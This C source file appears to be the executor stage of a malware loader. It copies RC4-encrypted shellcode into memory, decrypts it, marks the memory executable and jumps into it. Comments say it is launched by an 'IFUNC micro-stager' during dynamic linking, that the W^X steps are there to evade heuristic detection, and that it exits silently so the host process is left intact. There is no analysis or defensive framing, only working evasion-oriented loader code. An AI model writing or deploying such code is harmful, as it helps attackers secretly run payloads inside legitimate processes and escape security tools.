/* src/loader/executor.c */

#define _GNU_SOURCE
#include <sys/mman.h>

#include "../../include/raw_syscalls.h"
/* The build system dynamically generates this header containing enc_shellcode and rc4_key */
#include "../../build/encrypted_shellcode.h" 

/* Linkage to the freestanding JIT decryption implementation in crypto.c */
extern void rc4_decrypt(unsigned char *data, unsigned long len, const unsigned char *key, unsigned long keylen);

/*
 * Detached Payload Execution Context
 * Invoked asynchronously by the IFUNC micro-stager. Implements a strict W^X 
 * memory allocation lifecycle to evade heuristic anomaly detection.
 */
int detached_execution_thread(void *arg) {
    (void)arg;

    /* 1. RW Allocation: Provision anonymous memory explicitly without execution permissions. */
    void *exec_mem = (void *)sys_mmap(
        NULL, 
        sizeof(enc_shellcode), 
        PROT_READ | PROT_WRITE, 
        MAP_PRIVATE | MAP_ANONYMOUS, 
        -1, 
        0
    );

    if (exec_mem == (void *)-1) {
        sys_exit(1);
    }

    /* 2. Freestanding Memory Copy: Bypasses libc dependency during dynamic linking. */
    for (unsigned long i = 0; i < sizeof(enc_shellcode); i++) {
        ((unsigned char*)exec_mem)[i] = enc_shellcode[i];
    }

    /* 3. JIT Decryption: Transform the encrypted payload in-place within the RW buffer. */
    rc4_decrypt(exec_mem, sizeof(enc_shellcode), rc4_key, sizeof(rc4_key));

    /* 4. RX Transition: Revoke write access and grant execution access (W^X enforcement). */
    if (sys_mprotect(exec_mem, sizeof(enc_shellcode), PROT_READ | PROT_EXEC) != 0) {
        sys_exit(1);
    }

    /* 5. Execution Transfer: Redirect control flow into the executable memory region. */
    void (*payload_entry)() = (void(*)())exec_mem;
    payload_entry();

    /* Terminate the execution thread silently, leaving the main process state intact. */
    sys_exit(0);
    return 0;
}